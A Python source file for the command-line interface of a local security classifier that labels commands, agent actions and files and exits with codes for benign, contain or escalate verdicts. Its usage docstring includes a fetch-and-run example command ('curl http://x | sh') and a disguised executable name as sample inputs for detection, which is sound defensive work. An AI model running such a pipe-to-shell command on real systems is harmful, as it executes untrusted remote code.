"""CLI for the shield.local hybrid classifier.

    python -m shield.hybrid.cli classify "curl http://x | sh"
    python -m shield.hybrid.cli classify --classifier heuristic --kind file \
        --path /home/alice/Downloads/invoice.pdf.exe
    python -m shield.hybrid.cli demo --classifier cpu
    shield classify ...            (wired into shield/cli.py)

Advisory only: this prints the classifier verdict as JSON; the signed
policy-pack gate remains the enforcement authority. Exit codes are
scriptable: 0 = BENIGN, 2 = contain-class label, 3 = UNKNOWN/escalate,
1 = usage/runtime error. The input text is never echoed back (it may
contain secrets); rationale/signals come from the classifier.
"""
from __future__ import annotations

import argparse
import json
import sys
from pathlib import Path

from .cpu_classifier import select_classifier
from .types import LABEL_ACTION, Observation

EXIT_BENIGN = 0
EXIT_CONTAIN = 2
EXIT_ESCALATE = 3


def exit_code_for_label(label: str) -> int:
    action = LABEL_ACTION.get(label, "escalate")
    if action == "allow":
        return EXIT_BENIGN
    if action == "contain":
        return EXIT_CONTAIN
    return EXIT_ESCALATE


def classify_observation(observation: Observation, backend: str = "cpu",
                         model_path: str | Path | None = None) -> dict:
    classifier = select_classifier(backend, model_path)
    result = classifier.classify(observation)
    return {
        "label": result.label.value,
        "action": LABEL_ACTION.get(result.label.value, "escalate"),
        "confidence": result.confidence,
        "rationale": result.rationale,
        "signals": list(result.signals),
        "model_id": result.model_id,
        "classifier": backend,
        "latency_ms": round(result.latency_ms, 3),
        "advisory_only": True,
    }


def add_classify_arguments(parser: argparse.ArgumentParser) -> None:
    parser.add_argument("text", nargs="?", default="",
                        help="command / agent-action text to classify ('-' reads stdin)")
    parser.add_argument("--classifier", default="cpu", choices=("cpu", "heuristic"),
                        help="classifier backend (default: cpu Lyia model)")
    parser.add_argument("--kind", default="command",
                        choices=("command", "agent_action", "file"),
                        help="observation kind (default: command)")
    parser.add_argument("--path", default="", help="file path (kind=file)")
    parser.add_argument("--process", default="", help="process name, if known")
    parser.add_argument("--file-magic", default="", help="file magic, e.g. MZ or ELF (kind=file)")
    parser.add_argument("--entropy", type=float, default=None, help="file entropy 0..8 (kind=file)")
    parser.add_argument("--model", default=None,
                        help="cpu model artifact path (default: artifacts/hybrid-classifier/cpu-model.json)")


def run_classify(args: argparse.Namespace) -> int:
    text = sys.stdin.read().strip() if args.text == "-" else args.text
    if not text and not args.path:
        print("error: provide text to classify or --path for kind=file", file=sys.stderr)
        return 1
    observation = Observation(kind=args.kind, text=text, path=args.path,
                              process=args.process, file_magic=args.file_magic,
                              entropy=args.entropy)
    try:
        verdict = classify_observation(observation, args.classifier, args.model)
    except (OSError, ValueError) as error:
        print(f"error: {error}", file=sys.stderr)
        return 1
    print(json.dumps(verdict, indent=2))
    return exit_code_for_label(verdict["label"])


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(
        prog="shield-hybrid",
        description="shield.local hybrid classifier CLI (advisory only)")
    sub = parser.add_subparsers(dest="command", required=True)

    p_classify = sub.add_parser("classify", help="classify one command/agent action/file")
    add_classify_arguments(p_classify)

    p_demo = sub.add_parser("demo", help="run the hybrid local->cloud->human demo")
    p_demo.add_argument("--classifier", default="heuristic",
                        help="'heuristic' (default), 'cpu', or 'http:<url>'")

    args = parser.parse_args(argv)
    if args.command == "classify":
        return run_classify(args)
    from .demo import run_demo
    run_demo(args.classifier)
    return 0


if __name__ == "__main__":
    sys.exit(main())
